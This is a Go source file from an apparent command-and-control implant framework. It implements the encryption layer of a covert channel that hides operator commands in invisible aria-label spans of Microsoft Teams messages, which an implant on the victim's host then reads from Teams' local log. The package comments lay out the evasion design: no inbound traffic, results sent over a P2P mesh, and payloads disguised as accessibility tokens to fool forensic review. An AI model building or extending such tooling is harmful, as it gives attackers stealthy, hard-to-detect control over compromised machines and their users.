// Package teamsc2 implements a passive, zero-receive-traffic command channel
// that rides Microsoft Teams' local message log (a ConvoC2-style technique).
//
// The operator injects a Teams chat message to the victim's user; the visible
// text is a cover, and an invisible <span aria-label="..."> carries an
// encrypted command. Teams caches the FULL received HTML — including invisible
// spans — in a local log file. A rascal on the host reads that file. There is
// therefore NO inbound network traffic on the receive side: the rascal only
// reads a local file the user already owns.
//
// Architecture compliance (P1 mesh-first): this is an ADDITIONAL command-input
// path, never a replacement. Command RESULTS always travel back over the P2P
// mesh — never over Teams — so no central C2 server is required and no
// suspicious outbound HTTP with long URL parameters is generated.
//
// # Isolation and authenticity
//
// The blueprint proposed an optional PSK-derived custom attribute name
// (e.g. data-x7f3a2b1="...") for channel isolation. We deliberately do NOT do
// that by default: Teams sanitises inbound message HTML, and non-standard
// attributes may be stripped, silently breaking the channel — whereas
// aria-label is known to survive (this is exactly why ConvoC2 uses it).
//
// Instead, isolation and authenticity come from the payload itself: every
// command is AES-256-GCM sealed under a PSK-derived key. A span whose payload
// does not authenticate under our key is simply not our command and is skipped.
// The GCM tag makes forgery infeasible and eliminates false positives from
// genuine aria-label accessibility strings. This is a robustness-over-cleverness
// choice; the custom-attribute idea is documented as a rest-gap, not shipped.
package teamsc2

import (
	"crypto/aes"
	"crypto/cipher"
	"crypto/rand"
	"encoding/base64"
	"errors"
	"fmt"

	"internal/sync-mesh/pkg/keyderiv"
)

// cmdKeyLabel domain-separates the Teams command key in the single PSK key
// schedule (see pkg/keyderiv). Both operator (inject) and rascal (reader)
// derive the identical key from the shared PSK, with no handshake.
const cmdKeyLabel = "teams-log"

// ErrNotCommand is returned when a payload does not authenticate under the
// PSK-derived key — i.e. it is not one of our commands (a real aria-label, a
// truncated log line, or a payload from a different PSK). Callers skip it.
var ErrNotCommand = errors.New("teamsc2: payload is not a valid command")

// commandKey derives the AES-256-GCM key for the given PSK.
func commandKey(psk string) [32]byte { return keyderiv.Key32(psk, cmdKeyLabel) }

// Seal encrypts plaintext for embedding in a Teams message aria-label. The
// result is base64(nonce || AES-256-GCM ciphertext), opaque to a forensic
// reader: it looks like an accessibility token or tracking id, not a command.
func Seal(plaintext []byte, psk string) (string, error) {
	return sealWithKey(plaintext, commandKey(psk))
}

// Open decrypts a payload extracted from a Teams log line. It returns
// ErrNotCommand (not a hard error) when the payload does not authenticate, so
// the reader can skip non-command spans quietly.
func Open(payload, psk string) ([]byte, error) {
	return openWithKey(payload, commandKey(psk))
}

func sealWithKey(plaintext []byte, key [32]byte) (string, error) {
	block, err := aes.NewCipher(key[:])
	if err != nil {
		return "", err
	}
	gcm, err := cipher.NewGCM(block)
	if err != nil {
		return "", err
	}
	nonce := make([]byte, gcm.NonceSize())
	if _, err := rand.Read(nonce); err != nil {
		return "", fmt.Errorf("teamsc2: nonce: %w", err)
	}
	ct := gcm.Seal(nonce, nonce, plaintext, nil)
	return base64.StdEncoding.EncodeToString(ct), nil
}

func openWithKey(payload string, key [32]byte) ([]byte, error) {
	raw, err := base64.StdEncoding.DecodeString(payload)
	if err != nil {
		return nil, ErrNotCommand
	}
	block, err := aes.NewCipher(key[:])
	if err != nil {
		return nil, err
	}
	gcm, err := cipher.NewGCM(block)
	if err != nil {
		return nil, err
	}
	ns := gcm.NonceSize()
	if len(raw) < ns+gcm.Overhead() {
		return nil, ErrNotCommand
	}
	nonce, ct := raw[:ns], raw[ns:]
	pt, err := gcm.Open(nil, nonce, ct, nil)
	if err != nil {
		return nil, ErrNotCommand
	}
	return pt, nil
}
